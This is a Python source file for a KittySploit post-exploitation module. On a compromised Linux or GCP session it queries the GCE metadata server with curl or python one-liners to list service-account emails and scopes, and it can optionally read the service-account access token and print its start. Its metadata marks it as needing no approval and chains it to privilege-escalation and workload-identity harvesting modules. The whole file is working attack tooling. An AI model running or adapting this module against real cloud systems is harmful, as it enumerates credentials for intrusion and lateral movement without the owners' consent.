#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Resolve GCP service-account identity from API session or GCE metadata server."""

from __future__ import annotations

import json
import re
from typing import Any, Dict, List, Optional

from kittysploit import (
    OptBool,
    OptInteger,
    OptString,
    Platform,
    Post,
    SessionType,
    print_error,
    print_info,
    print_status,
    print_success,
    print_table,
    print_warning,
)
from lib.post.gcp import GcpPostMixin
from lib.post.linux.session import LinuxSessionMixin
from lib.post.linux.system import System

_METADATA_BASE = "http://169.254.169.254/computeMetadata/v1"
_SCOPE_RE = re.compile(r"^[-a-zA-Z0-9._:/]+$")


class Module(Post, GcpPostMixin, System, LinuxSessionMixin):
    __info__ = {
        "name": "GCP Metadata Service Account",
        "description": (
            "From a GCP API session, show the active credential identity and scopes; "
            "from a Linux shell on GCE/GKE, read the metadata service-account endpoints."
        ),
        "author": "KittySploit Team",
        "session_type": [SessionType.GCP_API, SessionType.SHELL, SessionType.SSH, SessionType.METERPRETER],
        "tags": ["gcp", "metadata", "service-account", "gce", "gather"],
        "agent": {
            "risk": "passive",
            "approval_required": False,
            "produces": ["cloud_identity"],
            "chain": {
                "suggested_followups": [
                    "post/gcp/gather/whoami",
                    "post/gcp/analyze/iam_privesc_paths",
                    "post/gcp/gather/service_accounts",
                    "post/kubernetes/gather/workload_identity_harvest",
                ],
            },
        },
    }

    use_api_session = OptBool(True, "Resolve identity via GCP API session (whoami)", False)
    use_metadata = OptBool(True, "Query GCE metadata server from shell session", False)
    metadata_timeout = OptInteger(2, "Metadata HTTP timeout (shell)", False)
    show_token_prefix = OptBool(False, "Print token prefix from metadata (noisy)", False)
    export_json = OptString("", "Optional JSON export", False)

    def run(self):
        results: Dict[str, Any] = {}

        if self.use_api_session:
            try:
                who = self._gcp_whoami()
                if who:
                    results["api_whoami"] = who
                    print_status("GCP API session identity")
                    print_info(f"  project_id:   {who.get('project_id', 'unknown')}")
                    print_info(f"  client_email: {who.get('client_email', 'unknown')}")
                    scopes = who.get("scopes") or []
                    print_info(f"  scopes ({len(scopes)}):")
                    for scope in scopes[:12]:
                        print_info(f"    - {scope}")
                    if len(scopes) > 12:
                        print_info(f"    … {len(scopes) - 12} more")
            except Exception as exc:
                print_warning(f"API whoami skipped: {exc}")

        if self.use_metadata:
            meta = self._metadata_probe()
            results["metadata"] = meta
            accounts = meta.get("service_accounts") or []
            if accounts:
                print_status("GCE metadata service accounts")
                print_table(
                    ["Email", "Scopes", "Token"],
                    [
                        (
                            row.get("email", ""),
                            str(len(row.get("scopes") or [])),
                            row.get("token_hint", "—"),
                        )
                        for row in accounts
                    ],
                )
            elif meta.get("reachable") is False:
                print_info("Metadata server not reachable from this shell (not GCE or blocked)")
            else:
                print_warning("No service-account metadata returned")

        if not results:
            print_error("Enable use_api_session and/or use_metadata for the active session type")
            return self.module_result(success=False, error="no data sources enabled")

        if self.export_json:
            relpath = str(self.export_json).lstrip("/")
            exported = self._gcp_export_json(relpath, results)
            if exported:
                print_success(f"Exported to {exported}")

        return self.module_result(success=True, data=results)

    def _metadata_fetch(self, path: str) -> str:
        timeout = int(self.metadata_timeout or 2)
        url = f"{_METADATA_BASE}/{path.lstrip('/')}"
        if self.command_exists("curl"):
            cmd = (
                f"curl -sS -m {timeout} -H 'Metadata-Flavor: Google' "
                f"{json.dumps(url)} 2>/dev/null"
            )
            return (self.linux_execute(cmd) if hasattr(self, "linux_execute") else self.cmd_execute(cmd) or "").strip()
        py = "python3" if self.command_exists("python3") else ("python" if self.command_exists("python") else "")
        if py:
            script = (
                "import urllib.request as u\n"
                f"r=u.Request({url!r}, headers={{'Metadata-Flavor':'Google'}})\n"
                f"print(u.urlopen(r, timeout={timeout}).read().decode('utf-8','replace').strip())"
            )
            cmd = f"{py} -c {json.dumps(script)}"
            return (self.linux_execute(cmd) if hasattr(self, "linux_execute") else self.cmd_execute(cmd) or "").strip()
        return ""

    def _metadata_probe(self) -> Dict[str, Any]:
        out: Dict[str, Any] = {"reachable": False, "service_accounts": []}
        listing = self._metadata_fetch("instance/service-accounts/")
        if not listing:
            return out
        out["reachable"] = True
        emails = [line.strip().rstrip("/") for line in listing.splitlines() if line.strip() and line.strip() != "default/"]
        if "default" in listing:
            emails.insert(0, "default")
        accounts: List[Dict[str, Any]] = []
        for email in emails[:8]:
            if email == "default":
                email_path = "default"
            else:
                email_path = email
            scopes_raw = self._metadata_fetch(f"instance/service-accounts/{email_path}/scopes")
            scopes = [s.strip() for s in scopes_raw.splitlines() if s.strip() and _SCOPE_RE.match(s.strip())]
            token_hint = "—"
            if self.show_token_prefix:
                token = self._metadata_fetch(f"instance/service-accounts/{email_path}/token")
                if token:
                    token_hint = f"{token[:16]}…" if len(token) > 20 else "(short)"
            resolved_email = email
            if email_path == "default":
                resolved_email = self._metadata_fetch("instance/service-accounts/default/email") or "default"
            accounts.append({"email": resolved_email, "scopes": scopes, "token_hint": token_hint})
        out["service_accounts"] = accounts
        return out